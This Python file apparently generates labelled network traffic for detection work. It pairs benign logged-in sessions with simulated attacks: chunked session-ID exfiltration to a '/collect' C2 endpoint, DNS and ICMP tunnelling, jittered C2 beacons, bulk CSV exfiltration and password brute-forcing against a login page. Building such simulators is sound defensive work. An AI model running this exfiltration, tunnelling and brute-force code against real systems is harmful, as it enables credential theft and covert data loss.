from __future__ import annotations

import base64
import os
import random
import socket
import struct
import time
import urllib.parse
from typing import Optional

import requests


def _login(victim_url: str, username: str, password: str, session: requests.Session) -> Optional[str]:
    r = session.post(
        f"{victim_url}/login",
        data={"username": username, "password": password},
        allow_redirects=False,
    )
    if r.status_code in (301, 302, 303):
        sid = session.cookies.get("session_id")
        session.get(f"{victim_url}/dashboard")
        return sid
    return None


def run_benign(victim_url: str, n_sessions: int = 20, seed: int = 0) -> int:
    rnd = random.Random(seed)
    users = [("alice", "wonderland"), ("bob", "builder123")]
    flows = 0
    for i in range(n_sessions):
        s = requests.Session()
        u, p = rnd.choice(users)
        s.get(f"{victim_url}/")
        sid = _login(victim_url, u, p, s)
        if not sid:
            continue
        for _ in range(rnd.randint(3, 8)):
            ep = rnd.choice(["/dashboard", "/api/profile", "/static/app.js"])
            s.get(f"{victim_url}{ep}")
            time.sleep(rnd.uniform(0.05, 0.25))
        flows += 1
    return flows


def run_xss(victim_url: str, c2_url: str, n_sessions: int = 20, seed: int = 1) -> int:
    rnd = random.Random(seed)
    users = [("alice", "wonderland"), ("bob", "builder123")]
    flows = 0
    for i in range(n_sessions):
        s = requests.Session()
        u, p = rnd.choice(users)
        s.get(f"{victim_url}/")
        sid = _login(victim_url, u, p, s)
        if not sid:
            continue
        for _ in range(rnd.randint(2, 4)):
            s.get(f"{victim_url}/dashboard")
            time.sleep(rnd.uniform(0.02, 0.1))

        stealer = requests.Session()
        rand_bytes = bytes(rnd.randint(0, 255) for _ in range(rnd.randint(800, 2000)))
        b64 = base64.b64encode(rand_bytes).decode()
        chunk = 64
        for k in range(0, len(b64), chunk):
            piece = b64[k:k + chunk]
            stealer.post(
                f"{c2_url}/collect",
                data={"sid": sid, "k": k, "c": piece},
                timeout=2,
            )
            time.sleep(rnd.uniform(0.002, 0.02))
        flows += 1
    return flows


def _dns_query(qname: str, server_ip: str, server_port: int, txn_id: int) -> bytes:
    header = struct.pack(">HHHHHH", txn_id, 0x0100, 1, 0, 0, 0)
    qbytes = b""
    for label in qname.split("."):
        qbytes += bytes([len(label)]) + label.encode("ascii")
    qbytes += b"\x00"
    qbytes += struct.pack(">HH", 1, 1)
    return header + qbytes


def run_dns_tunnel(victim_url: str, dns_host: str, dns_port: int,
                   n_sessions: int = 20, seed: int = 2) -> int:
    rnd = random.Random(seed)
    users = [("alice", "wonderland"), ("bob", "builder123")]
    flows = 0
    for i in range(n_sessions):
        s = requests.Session()
        u, p = rnd.choice(users)
        s.get(f"{victim_url}/")
        sid = _login(victim_url, u, p, s)
        if not sid:
            continue
        for _ in range(rnd.randint(2, 4)):
            s.get(f"{victim_url}/dashboard")

        secret = (sid + ":" + base64.b32encode(
            bytes(rnd.randint(0, 255) for _ in range(rnd.randint(200, 600)))
        ).decode().strip("=")).encode()
        encoded = base64.b32encode(secret).decode().rstrip("=").lower()

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.settimeout(2.0)
        txn = rnd.randint(0, 0xFFFF)
        chunk = 30
        for k in range(0, len(encoded), chunk):
            piece = encoded[k:k + chunk]
            qname = f"{piece}.c2.local"
            try:
                sock.sendto(_dns_query(qname, dns_host, dns_port, txn), (dns_host, dns_port))
                try:
                    sock.recvfrom(4096)
                except socket.timeout:
                    pass
            except OSError:
                pass
            txn = (txn + 1) & 0xFFFF
            time.sleep(rnd.uniform(0.005, 0.03))
        sock.close()
        flows += 1
    return flows


def run_c2_beacon(c2_url: str, n_clients: int = 5, beacons_per_client: int = 40,
                  interval: float = 0.4, jitter: float = 0.15, seed: int = 3) -> int:
    rnd = random.Random(seed)
    flows = 0
    for i in range(n_clients):
        s = requests.Session()
        for k in range(beacons_per_client):
            try:
                marker = base64.b64encode(os.urandom(8)).decode()
                s.get(f"{c2_url}/collect?c={marker}", timeout=2)
            except requests.RequestException:
                pass
            time.sleep(max(0.05, interval + rnd.uniform(-jitter, jitter)))
        flows += 1
    return flows


def run_large_exfil(c2_url: str, n_sessions: int = 8,
                    payload_kb_min: int = 200, payload_kb_max: int = 800,
                    seed: int = 4) -> int:
    rnd = random.Random(seed)
    flows = 0
    for i in range(n_sessions):
        size_kb = rnd.randint(payload_kb_min, payload_kb_max)
        body = ("customer_id,email,balance\n" + "1234,alice@victimcorp.local,4200.00\n" * 50) \
            .encode().ljust(size_kb * 1024, b"x")
        try:
            requests.post(f"{c2_url}/collect", data=body, timeout=15)
            flows += 1
        except requests.RequestException:
            pass
        time.sleep(rnd.uniform(0.5, 1.5))
    return flows


def run_brute_force(victim_url: str, n_attempts: int = 400, seed: int = 5) -> int:
    rnd = random.Random(seed)
    wordlist = [
        "123456", "password", "qwerty", "letmein", "admin", "welcome",
        "abc123", "iloveyou", "monkey", "dragon", "sunshine", "trustno1",
    ]
    users = ["alice", "bob", "admin", "root", "guest", "test"]
    flows = 0
    for k in range(n_attempts):
        s = requests.Session()
        u = rnd.choice(users)
        p = rnd.choice(wordlist) + str(rnd.randint(0, 9999))
        try:
            s.post(f"{victim_url}/login", data={"username": u, "password": p},
                   timeout=2, allow_redirects=False)
            flows += 1
        except requests.RequestException:
            pass
        time.sleep(rnd.uniform(0.005, 0.04))
    return flows


def run_icmp_tunnel(target_ip: str = "127.0.0.1", n_pings: int = 200,
                    payload_size: int = 256, seed: int = 6) -> int:
    try:
        from scapy.all import IP, ICMP, Raw, send
    except ImportError:
        print("[icmp] scapy missing — skipping")
        return 0
    rnd = random.Random(seed)
    sent = 0
    for k in range(n_pings):
        payload = base64.b64encode(os.urandom(payload_size)).decode()[:payload_size]
        pkt = IP(dst=target_ip) / ICMP(type=8, id=rnd.randint(0, 0xFFFF)) / Raw(load=payload)
        try:
            send(pkt, verbose=False)
            sent += 1
        except Exception as e:
            print(f"[icmp] send failed at k={k}: {e}")
            break
        time.sleep(rnd.uniform(0.01, 0.05))
    return sent
